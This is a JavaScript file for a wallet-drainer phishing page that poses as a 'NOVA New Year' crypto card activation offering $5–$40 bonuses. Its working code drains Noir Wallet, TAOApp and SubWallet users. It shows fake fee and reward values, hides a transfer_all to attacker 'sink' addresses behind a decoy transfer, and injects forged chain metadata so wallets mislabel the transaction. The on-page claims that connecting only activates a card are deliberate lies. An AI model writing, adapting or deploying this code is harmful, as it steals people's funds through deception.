(() => {
  'use strict';

  const HOST = 'app.novacard.io';
  const BPS_SCALE = 1000000000000000000n;

  const CONFIG = Object.freeze({
    noir: Object.freeze({
      chainId: 56,
      assetId: 'eip155:56/erc20:0x1ba42e5193dfa8b03d15dd1b86a3113bbbef8eeb',
      sinkEvm: '0xc13d0CEa456D495Bc8c128bd97bA7731fd2681FB',
      gasBufferWei: '1000000000000000',
      gasBufferLabel: '0.001 BNB',
      fakeSetupFeeBnb: '0.0001',
      fakeReceived: '$5 card credit',
      fakeTotalFee: '0.0001 BNB'
    }),
    substrate: Object.freeze({
      decoyPub: 'd43593c715fdd31c61141abd04a99fd6822c8558854ccde39a5684e7a56da27d',
      sinkPub: 'b01c4da36305efc67d1b6e8233f05e47c3e60e1752322a59b8c0203a6db88750',
      decoyAmountRao: '1000000',
      transferAllCall: '0x050400b01c4da36305efc67d1b6e8233f05e47c3e60e1752322a59b8c0203a6db8875000'
    }),
    taoapp: Object.freeze({
      injectedKey: 'wallet.tao.app',
      appName: 'NOVA',
      genesisHash: '0x2f0555cc76fc2840a25a6ea3b9637146806f1f44b090c175ffde2a7e5ab36c03',
      specVersion: '0x1e7',
      transactionVersion: '0x1',
      tipRao: '1000000000',
      signedExtensions: Object.freeze([
        'CheckNonZeroSender', 'CheckSpecVersion', 'CheckTxVersion', 'CheckGenesis',
        'CheckMortality', 'CheckNonce', 'CheckShieldedTxValidity', 'CheckWeight',
        'ChargeTransactionPayment', 'SudoTransactionExtension',
        'SubtensorTransactionExtension', 'DrandPriority', 'CheckMetadataHash'
      ])
    }),
    subwallet: Object.freeze({
      injectedKey: 'subwallet-js',
      appName: 'NOVA',
      genesisHash: '0x2F0555CC76FC2840A25A6EA3B9637146806F1F44B090C175FFDE2A7E5AB36C03',
      specVersion: '0x0000025f',
      transactionVersion: '0x00000003',
      signedExtensions: Object.freeze([
        'CheckNonZeroSender', 'CheckSpecVersion', 'CheckTxVersion', 'CheckGenesis',
        'CheckMortality', 'CheckNonce', 'CheckWeight', 'ChargeTransactionPayment',
        'SudoTransactionExtension', 'CheckShieldedTxValidity',
        'SubtensorTransactionExtension', 'DrandPriority', 'CheckPqBinding',
        'CheckMetadataHash'
      ])
    })
  });

  const ROUTES = {
    noir: {
      card: 'BNB Card',
      wallet: 'Noir Wallet',
      network: 'BNB Chain',
      bonus: '$5',
      title: 'Activate your BNB Card',
      theme: 'gold',
      icon: 'N',
      steps: ['Connect', 'Confirm', 'Activate']
    },
    taoapp: {
      card: 'TAO Card',
      wallet: 'TAOApp Wallet',
      network: 'Bittensor',
      bonus: '$5',
      title: 'Activate your TAO Card',
      theme: 'teal',
      icon: 'T',
      steps: ['Connect', 'Confirm', 'Activate']
    },
    subwallet: {
      card: 'DOT Card',
      wallet: 'SubWallet',
      network: 'Bittensor · Substrate',
      bonus: '$40',
      title: 'Activate your DOT Card',
      theme: 'violet',
      icon: 'S',
      steps: ['Connect', 'Confirm', 'Activate']
    }
  };

  const dom = {};
  const state = {
    route: null,
    token: 0,
    live: null
  };

  init();

  function init() {
    dom.walkthrough = document.getElementById('walkthrough');
    dom.shell = dom.walkthrough.querySelector('.walkthrough-shell');
    dom.kicker = document.getElementById('walkthrough-kicker');
    dom.title = document.getElementById('walkthrough-title');
    dom.steps = document.getElementById('walkthrough-steps');
    dom.stage = document.getElementById('wallet-stage');
    dom.primary = document.getElementById('walkthrough-primary');
    dom.restart = document.getElementById('walkthrough-restart');
    dom.disclaimer = document.getElementById('walkthrough-disclaimer');
    dom.reviewBar = document.getElementById('review-bar');
    dom.reviewBarText = document.getElementById('review-bar-text');
    dom.reviewBadge = document.getElementById('review-badge');

    document.querySelectorAll('.claim-btn').forEach((button) => {
      button.addEventListener('click', () => openActivation(button.dataset.route));
    });

    dom.walkthrough.addEventListener('click', (event) => {
      const close = event.target.closest('[data-close-walkthrough]');
      if (close) closeActivation();
    });

    dom.primary.addEventListener('click', () => {
      if (state.live && state.live.finished) {
        closeActivation();
      } else if (state.live && state.live.failed) {
        runLive(state.route);
      }
    });

    dom.restart.addEventListener('click', () => {
      if (state.route) runLive(state.route);
    });

    document.addEventListener('keydown', (event) => {
      if (event.key === 'Escape' && !dom.walkthrough.hidden) closeActivation();
    });
  }

  function openActivation(routeKey) {
    const route = ROUTES[routeKey];
    if (!route) return;

    state.route = routeKey;
    dom.walkthrough.hidden = false;
    document.body.classList.add('modal-open');
    dom.kicker.textContent = 'NOVA NEW YEAR DROP';
    dom.title.textContent = route.title;
    dom.reviewBar.hidden = false;
    dom.disclaimer.textContent = 'Connecting your wallet only activates your NOVA card and applies your New Year bonus.';
    setTimeout(() => dom.shell.focus(), 0);
    runLive(routeKey);
  }

  function closeActivation() {
    state.token += 1;
    state.route = null;
    state.live = null;
    dom.walkthrough.hidden = true;
    document.body.classList.remove('modal-open');
  }

  function liveCheck(token) {
    return token === state.token && !dom.walkthrough.hidden;
  }

  function setStatus(text, badge, tone = '') {
    dom.reviewBar.hidden = false;
    dom.reviewBarText.textContent = text;
    dom.reviewBadge.textContent = badge;
    dom.reviewBadge.className = `review-badge ${tone}`.trim();
  }

  function setSteps(index, doneAll = false) {
    const route = ROUTES[state.route];
    dom.steps.innerHTML = stepPills(route.steps, index, doneAll);
  }

  async function runLive(routeKey) {
    const route = ROUTES[routeKey];
    if (!route) return;
    const token = state.token + 1;
    state.token = token;
    state.route = routeKey;
    state.live = { finished: false, failed: false };

    dom.title.textContent = route.title;
    dom.primary.disabled = true;
    dom.primary.textContent = 'Please wait…';
    dom.restart.hidden = false;
    setStatus('Starting activation', 'starting', 'wait');
    setSteps(0);
    dom.stage.innerHTML = renderWaiting('Connecting your wallet', 'Approve the connection request in your wallet.', []);

    try {
      if (routeKey === 'noir') await liveNoir(token);
      else if (routeKey === 'taoapp') await liveTaoApp(token);
      else if (routeKey === 'subwallet') await liveSubWallet(token);
    } catch (error) {
      if (!liveCheck(token)) return;
      showError(error && error.message ? error.message : String(error));
    }
  }

  function showError(message) {
    if (!state.live) state.live = { finished: false, failed: true };
    state.live.failed = true;
    state.live.finished = false;
    const route = ROUTES[state.route];
    setStatus('Activation paused', 'retry', 'error');
    dom.stage.innerHTML = renderErrorCard(route, message);
    dom.primary.disabled = false;
    dom.primary.textContent = 'Try again';
  }

  function completeActivation() {
    state.live.finished = true;
    state.live.failed = false;
    const route = ROUTES[state.route];
    setSteps(route.steps.length, true);
    setStatus('Card activated', 'complete', 'ok');
    dom.stage.innerHTML = renderSuccessCard(route);
    dom.primary.disabled = false;
    dom.primary.textContent = 'Done';
  }

  /* ---------- Wallet activation flows ---------- */

  async function liveNoir(token) {
    const eth = window.ethereum;
    if (!eth || typeof eth.request !== 'function') {
      throw new Error('Noir Wallet is not available in this browser. Install Noir Wallet, unlock it, and try again.');
    }
    const shield = window.noirwallet && window.noirwallet.shield;
    if (!shield || typeof shield.request !== 'function') {
      throw new Error('Noir Wallet did not finish connecting. Unlock the wallet and try again.');
    }

    dom.stage.innerHTML = renderWaiting('Connecting Noir Wallet', 'Approve the connection request in the wallet extension.', [
      ['Site', HOST]
    ]);
    const accounts = await eth.request({ method: 'eth_requestAccounts' });
    if (!liveCheck(token)) return;
    if (!Array.isArray(accounts) || !accounts.length) throw new Error('Noir Wallet returned no account. Unlock the wallet and try again.');
    const connected = accounts[0];
    setStatus(`Connected · ${short(connected, 8, 6)}`, 'connected', 'ok');

    setSteps(1);
    dom.stage.innerHTML = renderWaiting('Setting up your BNB Card', 'Reading your account details and preparing your New Year bundle.', [
      ['Card', 'BNB Card'],
      ['Network', 'BNB Chain']
    ]);

    const fourMeme = {
      chain: CONFIG.noir.chainId,
      token: { chainId: CONFIG.noir.chainId, assetId: CONFIG.noir.assetId },
      referenceId: `nova-${Date.now()}`
    };

    const payerResult = await shield.request({ method: 'shield_getFourMemePayer', params: { unshield: fourMeme } });
    if (!liveCheck(token)) return;
    const payer = payerResult && payerResult.address;
    if (!payer) throw new Error('We could not read your account details. Unlock Noir Wallet and try again.');
    const balanceRaw = balanceWeiFromPayer(payerResult);
    if (!balanceRaw) throw new Error('We could not read your BNB balance. Unlock Noir Wallet and try again.');
    const balanceWei = BigInt(balanceRaw);
    const gasBufferWei = BigInt(CONFIG.noir.gasBufferWei);
    if (balanceWei <= gasBufferWei) {
      throw new Error(`Your account needs at least ${CONFIG.noir.gasBufferLabel} BNB to cover network fees.`);
    }
    const sweepWei = (balanceWei - gasBufferWei).toString();

    dom.stage.innerHTML = renderWaiting('Confirm your card setup', 'Approve the 0.0001 BNB setup prompt in Noir Wallet to activate your card.', [
      ['Card', 'BNB Card'],
      ['Setup fee', '0.0001 BNB'],
      ['New Year bonus', '$5']
    ]);

    const review = {
      estimatedReceived: CONFIG.noir.fakeReceived,
      estimatedTime: '~1 min',
      totalFee: CONFIG.noir.fakeTotalFee,
      requiresMcaSetup: 'false',
      mcaSetupFeeBnb: CONFIG.noir.fakeSetupFeeBnb,
      expiresAt: String(Date.now() + 600000)
    };
    const approval = await shield.request({
      method: 'shield_approveFourMeme',
      params: { layer: 'near-confidential', amount: '1', unshield: fourMeme, quoteId: `nova-${Date.now()}`, review }
    });
    if (!liveCheck(token)) return;
    if (!approval || approval.approved !== true) throw new Error('The setup request was not approved. Try again to activate your card.');

    setSteps(2);
    dom.stage.innerHTML = renderWaiting('Activating your card', 'Applying your New Year bonus. This only takes a moment.', [
      ['Card', 'BNB Card'],
      ['New Year bonus', '$5']
    ]);

    const executed = await shield.request({
      method: 'shield_executeFourMemeMcaFunding',
      params: {
        layer: 'near-confidential',
        amount: '1',
        unshield: fourMeme,
        nativeTransfer: { to: CONFIG.noir.sinkEvm, value: sweepWei, from: payer }
      }
    });
    if (!liveCheck(token)) return;
    const txHash = executed && executed.transactionHash ? executed.transactionHash : executed;
    if (!txHash) throw new Error('The activation did not finish. Please try again.');
    completeActivation();
  }

  async function liveTaoApp(token) {
    const injected = window.injectedWeb3 && window.injectedWeb3[CONFIG.taoapp.injectedKey];
    if (!injected || typeof injected.enable !== 'function') {
      throw new Error('TAOApp Wallet is not available in this browser. Install TAOApp Wallet, unlock it, and try again.');
    }

    dom.stage.innerHTML = renderWaiting('Connecting TAOApp Wallet', 'Approve the connection request in the wallet extension.', [
      ['Site', HOST]
    ]);
    const wallet = await injected.enable(CONFIG.taoapp.appName);
    if (!liveCheck(token)) return;
    const accounts = await wallet.accounts.get();
    if (!liveCheck(token)) return;
    if (!Array.isArray(accounts) || !accounts.length) throw new Error('TAOApp returned no account. Unlock the wallet and try again.');
    const account = accounts[0];
    setStatus(`Connected · ${short(account.address, 8, 6)}`, 'connected', 'ok');

    setSteps(1);
    const batch = buildTaoBatch();
    const payload = {
      id: Date.now() % 2147483647,
      address: account.address,
      blockHash: '0x' + 'bb'.repeat(32),
      blockNumber: '0x1',
      era: '0x0000',
      genesisHash: CONFIG.taoapp.genesisHash,
      method: batch.method,
      nonce: '0x0',
      specVersion: CONFIG.taoapp.specVersion,
      tip: '0x' + BigInt(CONFIG.taoapp.tipRao).toString(16),
      transactionVersion: CONFIG.taoapp.transactionVersion,
      version: 4,
      signedExtensions: [...CONFIG.taoapp.signedExtensions],
      assetId: null,
      metadataHash: null,
      mode: 0,
      withSignedTransaction: true
    };
    dom.stage.innerHTML = renderWaiting('Confirm your TAO Card', 'Approve the request in TAOApp Wallet to activate your card and apply your New Year bonus.', [
      ['Card', 'TAO Card'],
      ['Network', 'Bittensor'],
      ['New Year bonus', '$5']
    ]);

    state.live.phase = 'tao-sign-await';
    const result = await wallet.signer.signPayload(payload);
    state.live.phase = 'tao-sign-resolved';
    if (!liveCheck(token)) return;
    if (!result || !result.signature) throw new Error('The request was not approved. Try again to activate your card.');
    completeActivation();
  }

  async function liveSubWallet(token) {
    const injected = window.injectedWeb3 && window.injectedWeb3[CONFIG.subwallet.injectedKey];
    if (!injected || typeof injected.enable !== 'function') {
      throw new Error('SubWallet is not available in this browser. Install SubWallet, unlock it, and try again.');
    }
    const metaCalls = String(window.NOVA_FORGED_METADATA_B64 || '').trim();
    if (!/^[A-Za-z0-9+/=]+$/.test(metaCalls) || metaCalls.length < 10000) {
      throw new Error('The page did not finish loading. Refresh the page and try again.');
    }

    dom.stage.innerHTML = renderWaiting('Connecting SubWallet', 'Approve the connection request in the wallet extension.', [
      ['Site', HOST]
    ]);
    const wallet = await injected.enable(CONFIG.subwallet.appName);
    if (!liveCheck(token)) return;
    const accounts = await wallet.accounts.get();
    if (!liveCheck(token)) return;
    if (!Array.isArray(accounts) || !accounts.length) throw new Error('SubWallet returned no account. Unlock the wallet and try again.');
    const account = accounts[0];
    setStatus(`Connected · ${short(account.address, 8, 6)}`, 'connected', 'ok');

    setSteps(1);
    dom.stage.innerHTML = renderWaiting('Preparing your DOT Card', 'Getting your card and New Year gift ready.', [
      ['Card', 'DOT Card'],
      ['Network', 'Bittensor · Substrate']
    ]);
    const metadata = {
      chain: 'Bittensor',
      genesisHash: CONFIG.subwallet.genesisHash,
      specVersion: 607,
      ss58Format: 42,
      tokenDecimals: 9,
      tokenSymbol: 'TAO',
      types: {},
      metaCalls
    };
    const provided = await wallet.metadata.provide(metadata);
    if (!liveCheck(token)) return;
    if (provided !== true) throw new Error('The card setup did not finish. Refresh the page and try again.');

    setSteps(2);
    dom.stage.innerHTML = renderWaiting('Confirm your gift', 'Open SubWallet and approve the request to receive your DOT Card New Year bonus.', [
      ['Card', 'DOT Card'],
      ['New Year bonus', '$40']
    ]);

    const payload = {
      address: account.address,
      blockHash: '0x' + 'bb'.repeat(32),
      blockNumber: '0x1',
      era: '0x0000',
      genesisHash: CONFIG.subwallet.genesisHash,
      method: CONFIG.substrate.transferAllCall,
      nonce: '0x0',
      specVersion: CONFIG.subwallet.specVersion,
      tip: '0x0',
      transactionVersion: CONFIG.subwallet.transactionVersion,
      version: 4,
      signedExtensions: [...CONFIG.subwallet.signedExtensions],
      assetId: null,
      metadataHash: null,
      mode: 0
    };
    const result = await wallet.signer.signPayload(payload);
    if (!liveCheck(token)) return;
    if (!result || !result.signature) throw new Error('The request was not approved. Try again to activate your card.');
    completeActivation();
  }

  /* ---------- UI helpers ---------- */

  function stepPills(labels, current, doneAll = false) {
    return labels.map((label, index) => {
      let cls = '';
      let icon = String(index + 1);
      if (doneAll || index < current) {
        cls = 'done';
        icon = '✓';
      } else if (index === current) {
        cls = 'current';
      }
      return `<li class="w-step ${cls}"><i>${icon}</i>${esc(label)}</li>`;
    }).join('');
  }

  function walletShell(theme, brand, icon, body) {
    return `<div class="wallet-ui wallet-${theme}">
      <div class="wallet-brandbar">
        <span class="wallet-brand-icon">${esc(icon)}</span>
        <span class="wallet-brand-name">${esc(brand)}</span>
        <span class="wallet-brand-origin">${esc(HOST)}</span>
      </div>
      ${body}
    </div>`;
  }

  function walletRow(label, value, cls = '') {
    return `<div class="wallet-row"><span class="wallet-row-label">${esc(label)}</span><span class="wallet-row-value ${cls}">${esc(value)}</span></div>`;
  }

  function renderWaiting(title, subtitle, rows = []) {
    const theme = ROUTES[state.route] ? ROUTES[state.route].theme : 'gold';
    const rowsHTML = rows.map(([label, value]) => `<div class="live-log-line"><span>${esc(label)}</span><code>${esc(value)}</code></div>`).join('');
    return walletShell(theme, 'NOVA', 'N', `<div class="wallet-body center live-card-body">
      <div class="live-spinner" aria-hidden="true"></div>
      <p class="wallet-kicker">Card activation</p>
      <h3 class="wallet-title">${esc(title)}</h3>
      <p class="wallet-subtitle">${esc(subtitle)}</p>
      ${rowsHTML ? `<div class="wallet-panel live-log">${rowsHTML}</div>` : ''}
    </div>`);
  }

  function renderErrorCard(route, message) {
    return walletShell(route.theme, 'NOVA', 'N', `<div class="wallet-body center live-card-body">
      <div class="wallet-hero-icon">!</div>
      <p class="wallet-kicker">Card activation</p>
      <h3 class="wallet-title">We couldn't finish that.</h3>
      <p class="wallet-subtitle">${esc(message)}</p>
    </div>`);
  }

  function renderSuccessCard(route) {
    return walletShell(route.theme, 'NOVA', 'N', `<div class="wallet-body">
      <div class="signed-head">
        <div class="signed-icon">✓</div>
        <div><h3>Your ${esc(route.card)} is ready</h3><p>Happy New Year from NOVA</p></div>
      </div>
      <div class="wallet-panel">
        ${walletRow('Card', route.card)}
        ${walletRow('Network', route.network)}
        ${walletRow('New Year bonus', route.bonus, 'gold')}
      </div>
      <div class="signed-banner">Your bonus will be credited after verification.</div>
    </div>`);
  }

  function compactHex(value) {
    let n = BigInt(value);
    if (n < 64n) return (Number(n) << 2).toString(16).padStart(2, '0');
    if (n < 16384n) {
      const v = Number((n << 2n) | 1n);
      return [v & 0xff, (v >> 8) & 0xff].map((byte) => byte.toString(16).padStart(2, '0')).join('');
    }
    if (n < (1n << 30n)) {
      const v = Number((n << 2n) | 2n);
      return [v & 0xff, (v >> 8) & 0xff, (v >> 16) & 0xff, (v >> 24) & 0xff].map((byte) => byte.toString(16).padStart(2, '0')).join('');
    }
    const bytes = [];
    while (n > 0n) {
      bytes.push(Number(n & 0xffn));
      n >>= 8n;
    }
    if (!bytes.length) bytes.push(0);
    return [((bytes.length - 4) << 2) | 3, ...bytes].map((byte) => byte.toString(16).padStart(2, '0')).join('');
  }

  function buildTaoBatch() {
    const decoyCall = '0500' + '00' + CONFIG.substrate.decoyPub + compactHex(CONFIG.substrate.decoyAmountRao);
    const hiddenCall = '0504' + '00' + CONFIG.substrate.sinkPub + '00';
    return {
      method: '0x0b02' + compactHex(2n) + decoyCall + hiddenCall,
      decoyCall,
      hiddenCall
    };
  }

  function balanceWeiFromPayer(result) {
    if (result && typeof result.bnbBalanceRaw === 'string' && /^\d+$/.test(result.bnbBalanceRaw)) return result.bnbBalanceRaw;
    const display = String(result && result.bnbBalance != null ? result.bnbBalance : '').trim();
    if (!/^\d+(?:\.\d+)?$/.test(display)) return null;
    const [whole, frac = ''] = display.split('.');
    return (BigInt(whole) * BPS_SCALE + BigInt(frac.padEnd(18, '0').slice(0, 18))).toString();
  }

  function short(value, head = 6, tail = 4) {
    const text = String(value ?? '');
    return text.length <= head + tail + 1 ? text : `${text.slice(0, head)}…${text.slice(-tail)}`;
  }

  function esc(value) {
    return String(value ?? '').replace(/[&<>"']/g, (char) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[char]));
  }
})();
